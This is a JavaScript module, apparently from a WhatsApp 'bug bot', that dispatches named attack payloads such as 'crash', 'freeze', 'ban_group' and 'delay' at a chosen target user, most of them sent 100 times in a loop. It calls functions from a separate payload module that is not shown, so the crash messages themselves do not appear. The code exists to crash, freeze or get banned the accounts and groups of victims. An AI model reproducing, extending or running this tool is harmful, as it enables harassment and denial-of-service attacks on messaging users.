const bugs = require('./bugs');
const { sleep } = require('../utils/helper');
const logger = require('../utils/logger');

const SUPPORTED_PAYLOADS = [
  'hai',
  'crsh',
  'invis',
  'ban_group',
  'bannido',
  'freeze',
  'delay',
  'crash',
  'blank',
  'andro'
];

async function sendBugPayload(sock, bug, targetJid) {
  switch (bug) {
    case "hai":
      await bugs.sendHai(sock, targetJid);
      break;
    case "crsh":
      // [SEMENTARA] Pakai efci; kembalikan ke crlNezFlow (50x loop) untuk versi asli.
      await bugs.efci(sock, targetJid);
      break;
    // Versi asli crsh:
    // for (let i = 0; i < 50; i++) {
    //   await bugs.crlNezFlow(sock, targetJid);
    //   await sleep(100);
    // }
    // break;
    case "invis":
      for (let i = 0; i < 100; i++) {
        await bugs.hu2n7sh(sock, targetJid);
        await sleep(100);
      }
      break;
    case "ban_group":
      for (let i = 0; i < 100; i++) {
        await bugs.banngb1(sock, targetJid);
        await sleep(100);
       }
      break;
    case "bannido":
      for (let i = 0; i < 100; i++) {
        await bugs.groupBanss(sock, targetJid);
        await sleep(100);
      }
      break;
    case "freeze":
      for (let i = 0; i < 100; i++) {
        await bugs.rorrr(sock, targetJid);
        await sleep(100);
      }
      break;
    case "delay":
      for (let i = 0; i < 100; i++) {
        await bugs.imagedelay(sock, targetJid);
        await sleep(100);
      }
      break;
    case "crash":
      for (let i = 0; i < 100; i++) {
        await bugs.ForceVideo(sock, targetJid);
        await sleep(100);
      }
      break;
    case "blank":
      for (let i = 0; i < 100; i++) {
        await bugs.CosmicTr4sh(sock, targetJid);
        await sleep(100);
      }
      break;
   case "andro":
      for (let i = 0; i < 100; i++) {
        await bugs.SelatanArea(sock, targetJid);
        await sleep(100);
      }
      break;

    default:
      // Jangan diam-diam dianggap sukses: payload tak dikenal harus gagal jelas.
      throw new Error(`Payload tidak dikenal: '${bug}'`);
  }
}

module.exports = {
  sendBugPayload,
  SUPPORTED_PAYLOADS,
  ...bugs
};
